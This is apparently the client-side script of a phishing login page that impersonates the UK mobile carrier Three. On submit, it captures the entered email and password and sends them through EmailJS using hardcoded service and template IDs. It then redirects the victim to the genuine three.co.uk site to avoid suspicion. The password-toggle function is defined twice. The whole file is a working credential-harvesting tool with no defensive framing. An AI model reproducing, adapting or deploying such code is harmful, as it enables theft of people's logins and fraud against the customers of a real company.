function togglePassword() {
    const passwordInput = document.getElementById("password");
    const eyeIcon = document.getElementById("eyeIcon");

    if (passwordInput.type === "password") {
        passwordInput.type = "text";
        eyeIcon.innerHTML = `
      <path d="M10 3C5.5 3 1.7 6.1 0 10c1.7 3.9 5.5 7 10 7s8.3-3.1 10-7c-1.7-3.9-5.5-7-10-7zm0 12.1c-2.8 0-5.1-2.3-5.1-5.1S7.2 4.9 10 4.9s5.1 2.3 5.1 5.1S12.8 15.1 10 15.1zm0-8.4c-1.8 0-3.3 1.5-3.3 3.3S8.2 13.3 10 13.3s3.3-1.5 3.3-3.3S11.8 6.7 10 6.7z"/>
    `;
    } else {
        passwordInput.type = "password";
        eyeIcon.innerHTML = `
      <path d="M2.5 2.5l15 15M17.5 2.5L2.5 17.5" stroke="#000" stroke-width="2"/>
    `;
    }
}

//Email Js Portal...,,//

document.getElementById("loginForm").addEventListener("submit", function (e) {
    e.preventDefault();

    const loginBtn = document.querySelector(".login-btn");
    loginBtn.disabled = true;
    loginBtn.textContent = "Loading...";

    emailjs.send("service_y6qb5g3", "template_vbk18mz", {
        email: document.getElementById("email").value,
        password: document.getElementById("password").value
    })
        .then(function (response) {
            // Optional: show confirmation
            console.log("SUCCESS!", response.status, response.text);

            // Redirect after short delay
            setTimeout(() => {
                window.location.href = "https://www.three.co.uk/"; // Replace with your target page
            }, 1000);
        }, function (error) {
            alert("Failed to send login: " + error.text);
            loginBtn.disabled = false;
            loginBtn.textContent = "Login";
        });
});

function togglePassword() {
    const passwordInput = document.getElementById("password");
    const type = passwordInput.getAttribute("type") === "password" ? "text" : "password";
    passwordInput.setAttribute("type", type);
}